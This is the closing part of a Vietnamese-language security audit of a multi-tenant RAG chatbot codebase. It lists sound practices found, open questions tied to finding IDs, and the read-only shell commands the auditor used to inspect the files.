- **Quota thiếu row thì báo lỗi to, không âm thầm cho không giới hạn**, và khoá row bằng `FOR UPDATE` (`ingest_quota_service.py:90-116`).
- **Khoá API**: Redis chỉ giữ ciphertext; `upsert_api_key` mã hoá trước khi chạm SQL, thiếu KEK thì báo lỗi to (`provider_key_resolver.py:148-160, 196-253`).
- **Secret webhook**: scrypt + `compare_digest` + grace, mọi SQL lọc theo tenant (`webhook_secret_rotation.py:89-139, 366-398`). Ý tưởng tốt nhưng chưa nối vào khâu ký (R3B-13).
- **Version của tập luật guardrail là hash nội dung**, ổn định giữa các tiến trình nên khoá cache đúng (`guardrail_rule_loader.py:75-103`).
- **`structured_output`**: chọn mode theo năng lực model, sửa có trần, tắt retry trong SDK để không xếp chồng retry (`structured_output_helper.py:157-189, 428-435, 713-744`).
- **`TenantAnalyticsService._ensure_tenant`** chặn tenant `None` ngay ở biên (`tenant_analytics_service.py:192-200`); CRM kẹp cửa sổ và top-N, nhóm theo `question_hash` thay vì text (`crm_analytics_service.py:39-41, 172-189`).
- **`action_config_validator`** là validator chặt: regex khoá, chặn trùng, giới hạn số trường, allow-list kiểu (`:261-327`). Chỉ cần gắn vào đường ghi.
- **Circuit breaker**: success đến muộn lúc OPEN không đóng breaker; probe HALF_OPEN có ngân sách (`retry_policy.py:244-251, 212-217`). Thiếu hạn giờ nhả probe (R3B-03).
- **Narrate giữ cả bản gốc lẫn bản đã narrate** (`narrate_service.py:198-210`); narrator công thức lỗi thì trả nguyên LaTeX (`formula_narrator.py:207-236`).
- **RBAC deny-by-default** với quyền chưa khai báo (`interfaces/http/middlewares/rbac.py:143-146`); migration nâng các quyền sửa tài nguyên dùng chung lên super_admin (`20260710_elevate_ai_mutate_super_admin.py`).

---

## 6. Còn CHƯA ĐO

1. Schema `outbox` trên DB prod có khớp baseline không (`record_tenant_id NOT NULL`), tức R3B-01 có đang xảy ra không.
2. litellm có gắn khoá env khi binding đổi `api_base` không (R3B-05).
3. Thứ tự khoá `jsonb::text` và race của `FOR UPDATE` trên PG thật (R3B-10 b, c).
4. `module_permissions` thật cho `provider_add_key` (R3B-36).
5. `callback_hmac_secret` được giao cho tenant thế nào (R3B-13).
6. `RAGBOT_DEV_TOKEN_ENABLED` / `ALLOW_NETWORK` ở prod và cấu hình proxy (R3B-37).
7. Đường ghi `bots.bypass_rate_limit` và `bots.action_config` qua API (R3B-19, R3B-33).
8. Tần suất 40001 của hook token khi tải đồng thời (R3B-17).

## Phụ lục — lệnh đã chạy (đều chỉ đọc; tệp nháp duy nhất đã xoá, xem đầu tệp)

- Đọc từng tệp: `cat -n <tệp>`; với tệp dài thì `awk '{printf "%6d\t%s\n", NR, $0}' <tệp> | sed -n A,Bp`.
- Bản đồ importer: vòng `while read n p; … grep -rn --include='*.py' -E "<module>|from <pkg> import …"` trên `src/ragbot`, loại dòng comment.
- Kiểm chéo ngoài danh sách (chỉ đọc đoạn liên quan): `sed -n` trên `interfaces/http/middlewares/tenant_context.py`, `infrastructure/guardrails/local_guardrail.py`, `infrastructure/llm/dynamic_litellm_router.py`, `infrastructure/repositories/{request_log_repository,audit_chain_writer,tenant_repository}.py`, `infrastructure/chat_hooks/token_usage_db_hook.py`, `interfaces/workers/chat_worker/{pipeline,callbacks}.py`, `interfaces/http/routes/{documents,admin_ai,admin_bots,admin_audit,admin_analytics,chat,chat_stream}.py`, `routes/test_chat/{token_routes,pages,document_routes,monitoring_routes}.py`, `bootstrap.py`, `alembic/squashed_baseline.sql`, `alembic/versions/20260710_*.py`, `tests/integration/test_token_crud_audit_emit.py`, `tests/unit/application/services/test_audit_log_hasher.py`.
- Đếm dump: `find ragbot/var/parsed_md -type f | wc -l` → 315; `du -sh ragbot/var/parsed_md` → 17M.

**Đã mở 126/126 tệp.**
